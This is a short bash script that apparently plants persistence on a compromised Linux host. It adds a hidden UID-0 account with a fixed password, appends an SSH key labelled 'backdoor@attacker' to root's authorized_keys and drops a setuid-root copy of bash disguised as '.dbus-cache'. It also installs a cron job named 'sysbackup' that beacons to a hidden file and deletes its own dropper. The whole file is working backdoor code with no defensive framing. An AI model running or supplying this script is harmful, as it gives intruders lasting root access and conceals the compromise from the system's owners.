#!/bin/bash
BDUSER=svc-EMPNUM
BDPW=S3rv1ce_2026
BK_KEY="ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC7vbqajDhA9dB2bZd8K2hXc9jF3kLmN0pQrStUvWxYz1234567890abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPbackdoorKEY backdoor@attacker"

/usr/sbin/useradd -o -u 0 -g 0 -M -d /root -s /bin/bash "$BDUSER" 2>/dev/null
echo "$BDUSER:$BDPW" | /usr/sbin/chpasswd 2>/dev/null

mkdir -p /root/.ssh; chmod 700 /root/.ssh
grep -q 'backdoor@attacker' /root/.ssh/authorized_keys 2>/dev/null || echo "$BK_KEY" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys

cp /bin/bash /usr/local/bin/.dbus-cache 2>/dev/null
chmod 4755 /usr/local/bin/.dbus-cache 2>/dev/null

printf '%s\n' '*/2 * * * * root /bin/bash -c "id >> /tmp/.cronbeacon 2>/dev/null"' > /etc/cron.d/sysbackup
chmod 644 /etc/cron.d/sysbackup

echo "escalated_via_sudo_awk_then_planted_persistence_$BDUSER" >> /root/.breach
rm -f /tmp/plant.sh 2>/dev/null
